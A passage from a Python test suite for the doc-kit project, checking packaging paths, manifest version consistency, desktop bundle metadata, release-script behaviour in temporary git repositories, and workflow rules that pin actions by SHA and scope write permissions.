            proc.send_signal(signal.SIGINT)
            self.assertEqual(proc.wait(timeout=10), 130)
            drain_terminal_output(master, seen)
            self.assertNotIn(b"Traceback", bytes(seen))
        finally:
            os.close(master)


class TestInstalledPackagingPaths(unittest.TestCase):
    @staticmethod
    def _installed_layout_with_no_src_beside_the_package(td: str):
        site = pathlib.Path(td) / "site-packages"
        pkg_studio = site / "doc_kit" / "studio"
        return site, pkg_studio, site / "src" / "kit.css"

    def test_installed_package_is_not_a_checkout_and_finds_its_packaged_studio(self):
        with tempfile.TemporaryDirectory() as td:
            site, pkg_studio, src_css = self._installed_layout_with_no_src_beside_the_package(td)
            pkg_studio.mkdir(parents=True)
            (pkg_studio / "index.html").write_text("<html>__STUDIO_TOKEN__</html>", encoding="utf-8")

            with (
                unittest.mock.patch.object(doc_kit.paths, "REPO_ROOT", site),
                unittest.mock.patch.object(doc_kit.paths, "STUDIO_DIR", pkg_studio),
                unittest.mock.patch.object(doc_kit.paths, "SRC_CSS_PATH", src_css),
            ):
                self.assertFalse(doc_kit.studio._is_repo_checkout())
                self.assertEqual(doc_kit.studio._resolve_studio_dir(), pkg_studio)

    def test_checkout_only_defaults_fail_cleanly_outside_checkout(self):
        with tempfile.TemporaryDirectory() as td:
            site, pkg_studio, src_css = self._installed_layout_with_no_src_beside_the_package(td)
            pkg_studio.mkdir(parents=True)
            with (
                unittest.mock.patch.object(doc_kit.paths, "REPO_ROOT", site),
                unittest.mock.patch.object(doc_kit.paths, "STUDIO_DIR", pkg_studio),
                unittest.mock.patch.object(doc_kit.paths, "SRC_CSS_PATH", src_css),
            ):
                self._assert_checkout_only_defaults_exit_with_a_message(pathlib.Path(td))

    def _assert_checkout_only_defaults_exit_with_a_message(self, td: pathlib.Path):
        with self.assertRaises(SystemExit) as cm_pg:
            doc_kit.studio.cmd_playground(unittest.mock.Mock(out=None))
        self.assertIn("-o", str(cm_pg.exception))

        with self.assertRaises(SystemExit) as cm_bench:
            doc_kit.cli.cmd_bench(unittest.mock.Mock(input=None))
        self.assertIn("no input file", str(cm_bench.exception))

        with self.assertRaises(SystemExit) as cm_min_no_src:
            doc_kit.cli.cmd_minify(unittest.mock.Mock(src=None, out=None))
        self.assertIn("no input CSS", str(cm_min_no_src.exception))

        sample_css = td / "custom.css"
        sample_css.write_text("body { color: #fff; }\n", encoding="utf-8")
        with self.assertRaises(SystemExit) as cm_min_no_out:
            doc_kit.cli.cmd_minify(unittest.mock.Mock(src=str(sample_css), out=None))
        self.assertIn("-o", str(cm_min_no_out.exception), "explicit CSS without -o outside a checkout never overwrites site-packages")


class TestVersionConsistency(unittest.TestCase):
    @staticmethod
    def _read_cargo_workspace_version() -> str:
        in_ws_pkg = False
        for line in (REPO / "Cargo.toml").read_text(encoding="utf-8").splitlines():
            st = line.strip()
            if st.startswith("["):
                in_ws_pkg = st == "[workspace.package]"
                continue
            m = re.match(r'^version\s*=\s*"([^"]+)"', st) if in_ws_pkg else None
            if m:
                return m.group(1)
        raise AssertionError("missing [workspace.package].version in Cargo.toml")

    @staticmethod
    def _read_cargo_lock_versions(names: set) -> dict:
        found = {}
        cur_name = None
        for line in (REPO / "Cargo.lock").read_text(encoding="utf-8").splitlines():
            st = line.strip()
            if st == "[[package]]":
                cur_name = None
                continue
            if st.startswith("name = "):
                m = re.match(r'^name\s*=\s*"([^"]+)"', st)
                cur_name = m.group(1) if m else None
                continue
            m = re.match(r'^version\s*=\s*"([^"]+)"', st) if cur_name in names and st.startswith("version = ") else None
            if m:
                found[cur_name] = m.group(1)
        return found

    def test_manifests_and_lockfile_match(self):
        cargo_ver = self._read_cargo_workspace_version()
        self.assertRegex(cargo_ver, r"^\d+\.\d+\.\d+$")

        py_ver = doc_kit.version._read_pyproject_version(REPO / "pyproject.toml")
        self.assertEqual(py_ver, cargo_ver)

        plugin_data = json.loads((REPO / ".claude-plugin" / "plugin.json").read_text(encoding="utf-8"))
        self.assertEqual(plugin_data.get("version"), cargo_ver)

        lock_vers = self._read_cargo_lock_versions({"dockit-core", "doc-kit-studio"})
        self.assertEqual(lock_vers, {"dockit-core": cargo_ver, "doc-kit-studio": cargo_ver})

    def test_tauri_conf_omits_version_and_bundle_script_reads_workspace(self):
        tauri_conf = json.loads((REPO / "desktop" / "src-tauri" / "tauri.conf.json").read_text(encoding="utf-8"))
        self.assertNotIn("version", tauri_conf)

        bundle_path = REPO / "desktop" / "scripts" / "bundle-macos-app.py"
        spec = importlib.util.spec_from_file_location("bundle_macos_app", str(bundle_path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        self.assertEqual(mod.read_workspace_version(), self._read_cargo_workspace_version())

    def test_cli_version_flags(self):
        expected = f"dockit {self._read_cargo_workspace_version()}"
        for flag in ("--version", "-V"):
            r = run_cli(flag)
            self.assertEqual(r.returncode, 0, r.stderr)
            self.assertEqual(r.stdout.strip(), expected)

    def test_get_version_precedence(self):
        expected = self._read_cargo_workspace_version()
        with unittest.mock.patch.object(doc_kit.version.importlib.metadata, "version", return_value="9.9.9"):
            self.assertEqual(doc_kit.version._get_version(), expected)

        with tempfile.TemporaryDirectory() as td:
            fake_root = pathlib.Path(td)
            with (
                unittest.mock.patch.object(doc_kit.paths, "REPO_ROOT", fake_root),
                unittest.mock.patch.object(doc_kit.version.importlib.metadata, "version", return_value="1.2.3"),
            ):
                self.assertEqual(doc_kit.version._get_version(), "1.2.3")

            with (
                unittest.mock.patch.object(doc_kit.paths, "REPO_ROOT", fake_root),
                unittest.mock.patch.object(
                    doc_kit.version.importlib.metadata,
                    "version",
                    side_effect=doc_kit.version.importlib.metadata.PackageNotFoundError("doc-kit-studio"),
                ),
            ):
                self.assertEqual(doc_kit.version._get_version(), "0.0.0+unknown")


class TestDesktopBundleMetadata(unittest.TestCase):
    @staticmethod
    def _load_bundle_script():
        bundle_path = REPO / "desktop" / "scripts" / "bundle-macos-app.py"
        spec = importlib.util.spec_from_file_location("bundle_macos_app_meta", str(bundle_path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    def test_bundle_script_reads_tauri_conf_and_checks_host_path(self):
        mod = self._load_bundle_script()
        tauri_conf = mod.read_tauri_config()
        version = mod.read_workspace_version()
        with (REPO / "desktop" / "src-tauri" / "Info.plist").open("rb") as f:
            base_plist = plistlib.load(f)

        merged = mod.build_info_plist(base_plist, tauri_conf, version)
        self.assertEqual(merged["CFBundleName"], tauri_conf["productName"])
        self.assertEqual(merged["CFBundleDisplayName"], tauri_conf["productName"])
        self.assertEqual(merged["CFBundleIdentifier"], tauri_conf["identifier"])
        self.assertEqual(merged["CFBundleVersion"], version)
        self.assertEqual(merged["CFBundleShortVersionString"], version)
        self.assertEqual(
            merged["LSMinimumSystemVersion"],
            tauri_conf["bundle"]["macOS"]["minimumSystemVersion"],
        )

        with tempfile.TemporaryDirectory() as td:
            clean_bin = pathlib.Path(td) / "clean"
            clean_bin.write_bytes(b"\x00binary-without-host-path\x00")
            mod.verify_no_host_path_embedded(clean_bin, REPO)

            dirty_bin = pathlib.Path(td) / "dirty"
            dirty_bin.write_bytes(b"\x00" + str(REPO.resolve()).encode("utf-8") + b"\x00")
            with self.assertRaises(SystemExit):
                mod.verify_no_host_path_embedded(dirty_bin, REPO)

    def test_info_plist_matches_tauri_file_associations_and_retains_folder(self):
        tauri_conf = json.loads((REPO / "desktop" / "src-tauri" / "tauri.conf.json").read_text(encoding="utf-8"))
        with (REPO / "desktop" / "src-tauri" / "Info.plist").open("rb") as f:
            plist = plistlib.load(f)

        doc_types = plist.get("CFBundleDocumentTypes", [])
        by_name = {entry.get("CFBundleTypeName"): entry for entry in doc_types}
        self.assertIn("Folder", by_name)
        self.assertIn("public.folder", by_name["Folder"].get("LSItemContentTypes", []))

        for assoc in tauri_conf["bundle"]["fileAssociations"]:
            name = assoc["name"]
            self.assertIn(name, by_name, f"Info.plist missing CFBundleDocumentTypes entry for {name}")
            entry = by_name[name]
            self.assertEqual(entry.get("CFBundleTypeRole"), assoc["role"])
            self.assertEqual(entry.get("LSHandlerRank"), assoc["rank"])
            self.assertEqual(entry.get("CFBundleTypeExtensions"), assoc["ext"])
            self.assertEqual(entry.get("LSItemContentTypes"), assoc["contentTypes"])

    def test_makefile_app_target_uses_custom_protocol(self):
        mk = (REPO / "Makefile").read_text(encoding="utf-8")
        m = re.search(r"^app:.*(?:\n\t.*)+", mk, re.M)
        self.assertIsNotNone(m)
        self.assertIn("--features tauri/custom-protocol", m.group(0))

    def test_tauri_bundle_targets_and_adhoc_signing(self):
        tauri_conf = json.loads((REPO / "desktop" / "src-tauri" / "tauri.conf.json").read_text(encoding="utf-8"))
        bundle = tauri_conf["bundle"]
        self.assertEqual(bundle.get("targets"), ["dmg", "nsis", "deb", "rpm"])
        self.assertEqual(
            bundle.get("macOS", {}).get("signingIdentity"),
            "-",
            "intentional tripwire: update this assertion and the docs when switching from ad-hoc signing to Developer ID",
        )

    def test_collect_release_assets_sanitizes_names_and_checks_host_path(self):
        script_path = REPO / "desktop" / "scripts" / "collect-release-assets.py"
        spec = importlib.util.spec_from_file_location("collect_release_assets", str(script_path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)

        self.assertEqual(
            mod.sanitize_asset_name("doc-kit Studio_0.9.0_aarch64.dmg"),
            "doc-kit-studio_0.9.0_aarch64.dmg",
        )
        self.assertEqual(
            mod.sanitize_asset_name("doc-kit Studio_0.9.0_x64-setup.exe"),
            "doc-kit-studio_0.9.0_x64-setup.exe",
        )

        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            bundle_root = root / "target" / "release" / "bundle"
            (bundle_root / "dmg").mkdir(parents=True)
            (bundle_root / "dmg" / "doc-kit Studio_0.9.0_aarch64.dmg").write_bytes(b"dmg-payload")
            out_dir = root / "out"
            collected = mod.collect_bundles(bundle_root, ["dmg"], out_dir)
            self.assertEqual([p.name for p in collected], ["doc-kit-studio_0.9.0_aarch64.dmg"])
            self.assertEqual(collected[0].read_bytes(), b"dmg-payload")

            clean_bin = root / "clean-bin"
            clean_bin.write_bytes(b"\x00safe-release-binary\x00")
            mod.verify_no_host_path_embedded(clean_bin, root)

            dirty_bin = root / "dirty-bin"
            dirty_bin.write_bytes(b"\x00" + str(root.resolve()).encode("utf-8") + b"\x00")
            with self.assertRaises(SystemExit):
                mod.verify_no_host_path_embedded(dirty_bin, root)


class TestReleaseAutomation(unittest.TestCase):
    def setUp(self):
        self._saved_git_env = {k: os.environ.pop(k) for k in list(os.environ) if k.startswith("GIT_")}

    def tearDown(self):
        for k in list(os.environ):
            if k.startswith("GIT_"):
                os.environ.pop(k, None)
        os.environ.update(self._saved_git_env)

    @staticmethod
    def _load_release_script():
        script_path = REPO / "scripts" / "release.py"
        spec = importlib.util.spec_from_file_location("release_script_mod", str(script_path))
        mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(mod)
        return mod

    def test_version_validation_pyproject_classifier_and_changelog(self):
        mod = self._load_release_script()
        self.assertEqual(mod.validate_version("1.0.0"), (1, 0, 0))
        for bad in ("v1.0.0", "1.0", "1.0.0-beta.1", "abc"):
            with self.assertRaises(ValueError):
                mod.validate_version(bad)

        py_src = (REPO / "pyproject.toml").read_text(encoding="utf-8")
        py_100 = mod.update_pyproject_text(py_src, "1.0.0", 1)
        self.assertIn('version = "1.0.0"', py_100)
        self.assertIn("Development Status :: 5 - Production/Stable", py_100)
        self.assertNotIn("Development Status :: 4 - Beta", py_100)

        sec = mod.build_changelog_section(
            "1.0.0",
            "2026-12-07",
            [
                ("abc1234", "feat(studio): add new widget"),
                ("def5678", "fix(core): prevent crash"),
                ("9990001", "feat!: drop legacy format"),
            ],
        )
        self.assertIn("## [1.0.0] - 2026-12-07", sec)
        self.assertIn("### Breaking Changes", sec)
        self.assertIn("### Features", sec)
        self.assertIn("### Fixes", sec)

        existing = "# Changelog\n\n## [0.9.0] - 2026-12-07\n\nBaseline.\n"
        merged = mod.prepend_changelog(existing, sec, "1.0.0")
        self.assertLess(merged.index("## [1.0.0]"), merged.index("## [0.9.0]"))
        with self.assertRaises(ValueError):
            mod.prepend_changelog(merged, sec, "1.0.0")

    def test_a_hand_written_intro_leads_the_release_notes(self):
        mod = self._load_release_script()
        commits = [("abc1234", "feat(cli): add a menu")]
        intro = "First public release.\n\n### Highlights\n- one\n"
        sec = mod.build_changelog_section("1.0.0", "2026-12-09", commits, intro=intro)
        self.assertTrue(sec.startswith("## [1.0.0] - 2026-12-09\n\nFirst public release.\n\n### Highlights\n- one\n\n### Features\n"), sec)
        self.assertEqual(
            mod.build_changelog_section("1.0.0", "2026-12-09", commits),
            mod.build_changelog_section("1.0.0", "2026-12-09", commits, intro="  \n"),
        )
        with tempfile.TemporaryDirectory() as td:
            repo = pathlib.Path(td)
            self.assertEqual(mod.read_release_intro(repo, "1.0.0"), "")
            notes_dir = repo / "docs" / "release-notes"
            notes_dir.mkdir(parents=True)
            (notes_dir / "1.0.0.md").write_text(intro, encoding="utf-8")
            self.assertEqual(mod.read_release_intro(repo, "1.0.0"), intro)
            self.assertEqual(mod.read_release_intro(repo, "1.0.1"), "")

    def test_promote_stable_fast_forwards_stable_to_a_release_tag_and_never_back(self):
        mod = self._load_release_script()
        os.environ.update(
            GIT_AUTHOR_NAME="t",
            GIT_AUTHOR_EMAIL="t@t",
            GIT_COMMITTER_NAME="t",
            GIT_COMMITTER_EMAIL="t@t",
            GIT_CONFIG_GLOBAL=os.devnull,
            GIT_CONFIG_SYSTEM=os.devnull,
        )
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            sh = lambda line, cwd=root: subprocess.run(["sh", "-c", line], cwd=cwd, capture_output=True, text=True, check=True)  # noqa: E731
            sh("git init -q --bare -b main remote.git && git init -q -b main work")
            work = root / "work"
            sh("git remote add origin ../remote.git && git commit -q --allow-empty -m 'chore: start'", work)
            sh("git tag -a v0.9.0 -m v0.9.0 && git push -q origin main HEAD:refs/heads/stable", work)
            sh("git commit -q --allow-empty -m 'feat: more' && git tag -a v1.0.0 -m v1.0.0", work)
            mod.promote_stable(work, "1.0.0")
            remote_stable = sh("git rev-parse stable", root / "remote.git").stdout
            self.assertEqual(remote_stable, sh("git rev-parse 'v1.0.0^{commit}'", work).stdout)
            with self.assertRaises(subprocess.CalledProcessError, msg="stable never moves back to an older release"):
                mod.promote_stable(work, "0.9.0")
            with self.assertRaises(ValueError, msg="only a tag that exists can be promoted"):
                mod.promote_stable(work, "1.0.1")
            with self.assertRaises(ValueError, msg="a prerelease never reaches stable"):
                mod.promote_stable(work, "1.1.0-rc.1")
        self.assertRegex(
            (REPO / "Makefile").read_text(encoding="utf-8"),
            r'(?m)^promote-stable:.*## .*\n(?:\t.*\n)*\t\$\(PYTHON\) scripts/release\.py "\$\(V\)" --promote-stable$',
        )

    def test_a_release_has_content_and_its_notes_come_from_the_changelog(self):
        mod = self._load_release_script()
        with self.assertRaises(ValueError, msg="a tag with no commit since the last one releases nothing"):
            mod.build_changelog_section("1.0.1", "2026-12-09", [])
        changelog = (
            "# Changelog\n\n## [1.1.0] - 2026-12-10\n\n### Breaking Changes\n- **cli**: drop x (`abc`)\n\n### Fixes\n- y (`def`)\n\n"
            "## [1.0.0] - 2026-12-09\n\n### Features\n- z (`123`)\n\n## [0.9.0] - 2026-12-07\n\nBaseline.\n"
        )
        notes = mod.changelog_notes(changelog, "1.1.0")
        self.assertTrue(notes.startswith("### Breaking Changes\n- **cli**: drop x"), notes)
        self.assertIn("### Fixes\n- y", notes)
        self.assertNotIn("## [", notes)
        self.assertNotIn("z (`123`)", notes)
        with self.assertRaises(ValueError):
            mod.changelog_notes(changelog, "2.0.0")
        with self.assertRaises(ValueError, msg="a section without a single entry is not release notes"):
            mod.changelog_notes(changelog, "0.9.0")
        cli = [sys.executable, str(REPO / "scripts" / "release.py")]
        r = subprocess.run([*cli, "0.9.0", "--notes"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertRegex(r.stdout, r"(?m)^- \S")
        self.assertNotIn("## [0.9.0]", r.stdout)
        r = subprocess.run([*cli, "9.9.9", "--notes"], capture_output=True, text=True)
        self.assertEqual(r.returncode, 1)
        self.assertIn("no section for [9.9.9]", r.stderr)

    def test_release_workflow_never_re_releases_a_tag_and_smoke_tests_pypi(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        verify = wf[wf.index("\n  verify:") : wf.index("\n  build-python:")]
        self.assertIn('scripts/release.py "${TAG_NAME#v}" --notes', verify, "a tag without CHANGELOG entries fails before any build")
        draft = wf[wf.index("\n  publish-draft:") : wf.index("\n  verify-published-release:")]
        self.assertIn("actions/checkout@", draft)
        self.assertIn("--notes-file", draft)
        self.assertNotIn("--generate-notes", draft, "release notes are the CHANGELOG section, written by people")
        self.assertIn("isDraft", draft)
        self.assertIn("already published", draft, "a published tag is never released again; fixes take a new tag")
        smoke = wf[wf.index("\n  smoke-pypi:") :]
        self.assertIn("needs: [publish-pypi]", smoke)
        self.assertIn(f'"{DIST_NAME}==${{VERSION}}"', smoke)
        self.assertIn("dockit --version", smoke)

    def test_the_pypi_name_is_written_once_and_everyone_installs_that_name(self):
        self.assertEqual(DIST_NAME, "doc-kit-studio", "PyPI refuses doc-kit: it reads as the unrelated dockit")
        self.assertEqual(doc_kit.version.DIST_NAME, DIST_NAME)
        for doc in ("README.md", "README.ja.md"):
            self.assertIn(f"uv tool install {DIST_NAME}", (REPO / doc).read_text(encoding="utf-8"), doc)
        self.assertIn(f"register package `{DIST_NAME}`", (REPO / "CONTRIBUTING.md").read_text(encoding="utf-8"))

    def test_release_dry_run_rollback_on_ci_failure_and_success(self):
        mod = self._load_release_script()
        with tempfile.TemporaryDirectory() as td:
            dst = pathlib.Path(td) / "repo"
            dst.mkdir()
            for rel in (
                "Cargo.toml",
                "Cargo.lock",
                "pyproject.toml",
                "uv.lock",
                ".claude-plugin/plugin.json",
                "CHANGELOG.md",
            ):
                src = REPO / rel
                out = dst / rel
                out.parent.mkdir(parents=True, exist_ok=True)
                out.write_bytes(src.read_bytes())

            subprocess.run(["git", "init", "-q", "-b", "main"], cwd=dst, check=True)
            subprocess.run(["git", "config", "user.email", "t@t"], cwd=dst, check=True)
            subprocess.run(["git", "config", "user.name", "t"], cwd=dst, check=True)
            subprocess.run(["git", "config", "commit.gpgsign", "false"], cwd=dst, check=True)
            subprocess.run(["git", "config", "tag.gpgsign", "false"], cwd=dst, check=True)
            subprocess.run(["git", "add", "."], cwd=dst, check=True)
            subprocess.run(["git", "commit", "-q", "-m", "feat(core): initial commit"], cwd=dst, check=True)

            before_bytes = {rel: (dst / rel).read_bytes() for rel in mod.RELEASE_FILES}

            def fake_refresh_lock(repo_dir: pathlib.Path) -> None:
                lock = repo_dir / "Cargo.lock"
                lock.write_text(lock.read_text(encoding="utf-8") + "\n# lock-refreshed\n", encoding="utf-8")

            for downgrade_or_same_version in ("0.1.0", "0.9.0"):
                self.assertRaises(
                    ValueError, mod.run_release, dst, downgrade_or_same_version, dry_run=True, skip_fetch=True, date_str="2026-12-07"
                )
            with self.assertRaises(ValueError, msg="an invalid --since revision is refused"):
                mod.run_release(dst, "1.0.0", dry_run=True, skip_fetch=True, since_rev="nosuchrev", date_str="2026-12-07")

            mod.run_release(dst, "1.0.0", dry_run=True, skip_fetch=True, date_str="2026-12-07")
            for rel, data in before_bytes.items():
                self.assertEqual((dst / rel).read_bytes(), data, f"--dry-run with no prior tag modified {rel}")
            self.assertEqual(subprocess.check_output(["git", "tag"], cwd=dst, text=True).strip(), "")

            (dst / "Makefile").write_text("ci:\n\texit 1\n", encoding="utf-8")
            subprocess.run(["git", "add", "Makefile"], cwd=dst, check=True)
            subprocess.run(["git", "commit", "-q", "-m", "chore: failing ci"], cwd=dst, check=True)
            head_before = subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=dst, text=True).strip()

            with (
                unittest.mock.patch.object(mod, "refresh_cargo_lock", side_effect=fake_refresh_lock),
                self.assertRaises(subprocess.CalledProcessError),
            ):
                mod.run_release(dst, "1.0.0", skip_fetch=True, date_str="2026-12-07")
            for rel, data in before_bytes.items():
                self.assertEqual((dst / rel).read_bytes(), data, f"{rel} was not restored on CI failure")
            self.assertEqual(subprocess.check_output(["git", "rev-parse", "HEAD"], cwd=dst, text=True).strip(), head_before)
            self.assertEqual(subprocess.check_output(["git", "tag"], cwd=dst, text=True).strip(), "")
            self.assertEqual(subprocess.check_output(["git", "status", "--porcelain"], cwd=dst, text=True).strip(), "")

            index_of_an_outer_pre_commit_hook = pathlib.Path(td) / "outer-git-index"
            with (
                unittest.mock.patch.object(mod, "refresh_cargo_lock", side_effect=fake_refresh_lock),
                unittest.mock.patch.dict(os.environ, {"GIT_INDEX_FILE": str(index_of_an_outer_pre_commit_hook)}),
            ):
                mod.run_release(dst, "1.0.0", skip_fetch=True, skip_ci=True, date_str="2026-12-07")
            self.assertFalse(index_of_an_outer_pre_commit_hook.exists(), "release.py must not write to outer GIT_INDEX_FILE")
            self.assertIn('version = "1.0.0"', (dst / "Cargo.toml").read_text(encoding="utf-8"))
            self.assertIn("# lock-refreshed", (dst / "Cargo.lock").read_text(encoding="utf-8"))
            self.assertIn('version = "1.0.0"', (dst / "pyproject.toml").read_text(encoding="utf-8"))
            self.assertEqual(mod.manifest_versions(dst)["uv.lock (doc-kit-studio)"], "1.0.0")
            self.assertEqual(json.loads((dst / ".claude-plugin" / "plugin.json").read_text(encoding="utf-8"))["version"], "1.0.0")
            self.assertIn("## [1.0.0] - 2026-12-07", (dst / "CHANGELOG.md").read_text(encoding="utf-8"))
            self.assertEqual(subprocess.check_output(["git", "tag"], cwd=dst, text=True).strip(), "v1.0.0")
            self.assertEqual(
                subprocess.check_output(["git", "log", "-1", "--pretty=%s"], cwd=dst, text=True).strip(),
                "chore(release): v1.0.0",
            )

    def test_check_tag_holds_the_manifests_to_the_tag_and_the_tag_to_main(self):
        mod = self._load_release_script()
        with tempfile.TemporaryDirectory() as td:
            dst = pathlib.Path(td) / "repo"
            for rel in ("Cargo.toml", "Cargo.lock", "pyproject.toml", "uv.lock", ".claude-plugin/plugin.json"):
                (dst / rel).parent.mkdir(parents=True, exist_ok=True)
                (dst / rel).write_bytes((REPO / rel).read_bytes())
            version = mod.read_section_version((dst / "pyproject.toml").read_text(encoding="utf-8"), "[project]")
            for args in (["init", "-q", "-b", "main"], ["add", "."], ["-c", "commit.gpgsign=false", "commit", "-q", "-m", "chore: start"]):
                subprocess.run(["git", "-c", "user.email=t@t", "-c", "user.name=t", *args], cwd=dst, check=True)
            self.assertEqual(mod.check_tag(dst, version, skip_fetch=True), ["HEAD is not on origin/main"])
            subprocess.run(["git", "update-ref", "refs/remotes/origin/main", "HEAD"], cwd=dst, check=True)
            self.assertEqual(mod.check_tag(dst, version, skip_fetch=True), [])
            problems = mod.check_tag(dst, "9.9.9", skip_fetch=True)
            self.assertEqual(len(problems), 6, problems)
            for label in (
                "Cargo.toml",
                "pyproject.toml",
                "plugin.json",
                "Cargo.lock (dockit-core)",
                "Cargo.lock (doc-kit-studio)",
                "uv.lock (doc-kit-studio)",
            ):
                self.assertIn(label, "\n".join(problems))
        r = subprocess.run(
            [sys.executable, str(REPO / "scripts" / "release.py"), "9.9.9", "--check-tag", "--skip-fetch"], capture_output=True, text=True
        )
        self.assertEqual(r.returncode, 1)
        self.assertIn("pyproject.toml", r.stderr)
        make = (REPO / "Makefile").read_text(encoding="utf-8")
        self.assertIn('scripts/release.py "$(V)" --check-tag', make)
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        verify = wf[wf.index("\n  verify:") : wf.index("\n  build-python:")]
        self.assertIn('make check-release-tag V="${TAG_NAME#v}"', verify)

    def test_publishing_a_release_checks_its_tag_in_a_checkout_of_that_tag(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        job = wf[wf.index("\n  verify-published-release:") :]
        step = job[job.index("- name: Verify published tag is on main") :]
        script = step[step.index("run: |\n") + len("run: |\n") :].split("\n\n")[0]
        script = "\n".join(line[10:] for line in script.splitlines())
        env = {
            **os.environ,
            "GIT_CONFIG_GLOBAL": os.devnull,
            "GIT_CONFIG_NOSYSTEM": "1",
            "GIT_EDITOR": "false",
            "GIT_AUTHOR_NAME": "t",
            "GIT_AUTHOR_EMAIL": "t@example.invalid",
            "GIT_COMMITTER_NAME": "t",
            "GIT_COMMITTER_EMAIL": "t@example.invalid",
        }

        def git(cwd, *args):
            return subprocess.run(["git", *args], cwd=cwd, env=env, check=True, capture_output=True, text=True).stdout.strip()

        def verify(work, tag, sha):
            return subprocess.run(
                ["bash", "-e", "-c", script],
                cwd=work,
                env={**env, "TAG_NAME": tag, "GITHUB_SHA": sha},
                capture_output=True,
                text=True,
                timeout=60,
            )

        def clone_with_lightweight_tags_as_actions_checkout_v4_left_a_release_event(td, origin, work, on_main, off_main):
            git(td, "clone", "-q", "--no-tags", str(origin), str(work))
            git(work, "fetch", "-q", "--no-tags", "origin", "side")
            git(work, "tag", "v9.9.9", on_main)
            git(work, "tag", "v9.9.8", off_main)

        def fetch_annotated_tags_as_actions_checkout_v7_leaves_a_release_event(td, origin, work, on_main, off_main):
            git(td, "init", "-q", str(work))
            git(work, "remote", "add", "origin", str(origin))
            git(work, "fetch", "-q", "--prune", "origin", "+refs/heads/*:refs/remotes/origin/*", "+refs/tags/*:refs/tags/*")

        with tempfile.TemporaryDirectory() as td:
            origin = pathlib.Path(td, "origin")
            git(td, "init", "-q", "-b", "main", str(origin))
            git(origin, "commit", "-q", "--allow-empty", "-m", "chore(release): v9.9.9")
            git(origin, "tag", "-a", "v9.9.9", "-m", "v9.9.9")
            on_main = git(origin, "rev-parse", "HEAD")
            git(origin, "checkout", "-q", "-b", "side")
            git(origin, "commit", "-q", "--allow-empty", "-m", "off main")
            git(origin, "tag", "-a", "v9.9.8", "-m", "v9.9.8")
            off_main = git(origin, "rev-parse", "HEAD")
            checkout_shapes = (
                clone_with_lightweight_tags_as_actions_checkout_v4_left_a_release_event,
                fetch_annotated_tags_as_actions_checkout_v7_leaves_a_release_event,
            )
            for shape in checkout_shapes:
                work = pathlib.Path(td, shape.__name__)
                shape(td, origin, work, on_main, off_main)
                r = verify(work, "v9.9.9", on_main)
                self.assertEqual(r.returncode, 0, r.stderr)
                self.assertNotEqual(verify(work, "v9.9.8", off_main).returncode, 0, "a tag off main must not publish")

    def test_release_workflow_gates_pypi_and_skill_dir(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        self.assertNotIn("--clobber", wf)
        self.assertIn("types: [published]", wf)
        self.assertIn("github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')", wf)
        self.assertNotIn("ENABLE_PYPI_PUBLISH", wf, "a variable that silently skips publishing hides why nothing reached PyPI")
        publish = wf[wf.index("\n  publish-pypi:") : wf.index("\n  smoke-pypi:")]
        self.assertIn("environment: pypi", publish, "the pypi environment's reviewer is the gate")
        self.assertIn("gh attestation verify", wf)
        self.assertIn("pypa/gh-action-pypi-publish@7245906fb61fa33a13554f9d5fb856fe61758086", wf)
        self.assertFalse((REPO / ".github" / "workflows" / "release-desktop.yml").exists())
        skill_md = (REPO / "skills" / "doc-kit" / "SKILL.md").read_text(encoding="utf-8")
        self.assertIn("${CLAUDE_SKILL_DIR}/scripts/dockit", skill_md)
        self.assertNotIn("python3 scripts/dockit", skill_md)
        marketplace = json.loads((REPO / ".claude-plugin" / "marketplace.json").read_text(encoding="utf-8"))
        plugins = marketplace.get("plugins", [])
        self.assertEqual(len(plugins), 1)
        self.assertEqual(
            plugins[0].get("source"),
            {"source": "github", "repo": "chaudepark/doc-kit", "ref": "stable"},
        )


class TestRepositoryContracts(unittest.TestCase):
    def test_release_workflow_pins_every_action_by_sha_and_scopes_permissions(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        uses = re.findall(r"(?m)^\s*-?\s*uses:\s*([^\s#]+)", wf)
        self.assertGreater(len(uses), 10)
        loose = [u for u in uses if not u.startswith("./") and not re.search(r"@[0-9a-f]{40}$", u)]
        self.assertEqual(loose, [], "release.yml runs with write access: pin every action to a full commit SHA")
        self.assertRegex(wf, r"(?m)^permissions:\n  contents: read\n", "default token is read-only; jobs widen it themselves")
        pypi = wf[wf.index("\n  publish-pypi:") :]
        self.assertRegex(pypi, r"(?m)^    environment: pypi$", "PyPI trusted publishing is bound to the `pypi` environment name")
        self.assertRegex(pypi, r"(?m)^      id-token: write$")

    def test_only_publish_draft_and_publish_pypi_get_a_write_scope_in_release_yml(self):
        wf = (REPO / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
        jobs = re.split(r"(?m)^  ([a-z][\w-]*):\n", wf[wf.index("\njobs:\n") :])[1:]
        self.assertGreater(len(jobs) // 2, 5)
        writes = {}
        for name, body in zip(jobs[::2], jobs[1::2]):
            block = re.search(r"(?m)^    permissions:\n((?:      [\w-]+: \w+\n)+)", body)
            scopes = dict(re.findall(r"([\w-]+): (\w+)", block.group(1))) if block else {}
            writes.update({name: scopes} if "write" in scopes.values() else {})
        self.assertEqual(
            writes,
            {
                "publish-draft": {"contents": "write", "id-token": "write", "attestations": "write"},
                "publish-pypi": {"id-token": "write"},
            },
            "a new write scope in release.yml is a security change: say so in SECURITY.md section 7",
        )

    def test_every_workflow_pins_every_action_to_one_commit_sha(self):
        workflows = sorted((REPO / ".github" / "workflows").glob("*.yml"))
        self.assertGreaterEqual(len(workflows), 3)
        pins: dict = {}
        uses_of_published_actions = [
            (wf, action, ref, comment)
            for wf in workflows
            for action, ref, comment in re.findall(
